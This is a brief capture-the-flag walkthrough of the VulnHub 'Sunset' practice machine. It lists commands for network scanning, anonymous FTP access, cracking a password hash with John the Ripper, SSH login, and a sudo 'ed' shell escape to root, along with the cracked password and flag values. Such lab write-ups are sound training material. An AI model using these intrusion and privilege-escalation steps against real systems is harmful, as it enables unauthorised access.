Sunset VulnHub Walkthrough

Target: Beginner-friendly vulnerable machine from VulnHub.

Download Link: https://download.vulnhub.com/sunset/sunset.zip
Initial Setup

Download and extract the .zip file.

Import the VM into VirtualBox and start it.

Network Discovery

Scan local network to identify target IP:
sudo arp-scan -l

Identified IP: 10.0.2.8

Port Scanning

Scan for open ports and services:
nmap -sC -sV -Pn -T4 10.0.2.8

Open ports found: 21 (FTP), 22 (SSH)

FTP Access

Login with anonymous credentials:
ftp 10.0.2.8

Download backup file:
get backup

Cracking User Credentials

Extract sunset hash into a file sunset.txt

Crack hash using John the Ripper:
john --wordlist=/usr/share/wordlists/rockyou.txt sunset.txt

Password found: cheer14

SSH Access

Login as sunset user:
ssh sunset@10.0.2.8

Capture user flag:
cat ~/user.txt → 5b5b8e9b01ef27a1cc0a2d5fa87d7190

Privilege Escalation

Check sudo privileges:
sudo -l → sunset can run /usr/bin/ed as root

Exploit ed to get root shell:
sudo ed → !bin/sh

Confirm root:
whoami → root

Root Flag

Navigate to root directory and read flag:
cd /root
cat flag.txt

Summary:

Enumerated FTP and SSH services.

Cracked user password from FTP backup.

Used sudo privilege on ed for privilege escalation.

Captured both user and root flags.
